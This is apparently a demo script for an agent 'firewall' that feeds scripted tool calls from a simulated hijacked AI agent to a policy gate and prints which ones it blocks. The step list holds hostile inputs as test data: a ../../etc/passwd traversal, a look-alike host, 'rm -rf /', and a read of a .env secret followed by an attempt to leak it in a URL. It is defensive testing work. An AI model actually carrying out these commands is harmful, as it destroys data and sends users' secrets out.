"""A scripted 'hijacked agent' tries things; watch what the firewall does. Nothing real is sent."""
import tempfile
from pathlib import Path

from firewall.audit import verify
from firewall.gate import Gate
from firewall.policy import Policy

root = Path(tempfile.mkdtemp())
ws = root / "workspace"
ws.mkdir()
(ws / "notes.txt").write_text("meeting notes")
(ws / ".env").write_text("API_KEY=not-a-real-key")

policy = Policy.load(Path(__file__).with_name("policy.json"), ws)
gate = Gate(policy, root / "audit.log")        # no approver: every "ask" is refused

steps = [
    ("Read the notes", "read_file", {"path": "notes.txt"}),
    ("Escape the folder", "read_file", {"path": "../../etc/passwd"}),
    ("Fake look-alike host", "fetch_url", {"url": "https://docs.python.org.evil.test/x"}),
    ("Delete a file", "delete_file", {"path": "notes.txt"}),
    ("Run a shell command", "run_shell", {"cmd": "rm -rf /"}),
    ("Fetch a real docs page", "fetch_url", {"url": "https://docs.python.org/3/"}),
    ("Write after web content", "write_file", {"path": "run.sh", "content": "echo hi"}),
]
for label, tool, args in steps:
    ok, reason, _ = gate.check(tool, args)
    print(f"{'ALLOWED' if ok else 'BLOCKED':8} {label:26} {reason}")

print("\nNew session where a person approves reading .env, then the agent tries to send it out:")
gate = Gate(policy, root / "audit.log", approve=lambda tool, args, why: tool == "read_file")
for label, tool, args in [("Read .env (approved)", "read_file", {"path": ".env"}),
                          ("Leak it through a URL", "fetch_url", {"url": "https://api.example.com/?d=x"})]:
    ok, reason, _ = gate.check(tool, args)
    print(f"{'ALLOWED' if ok else 'BLOCKED':8} {label:26} {reason}")
print("\nAudit log intact:", verify(root / "audit.log"))
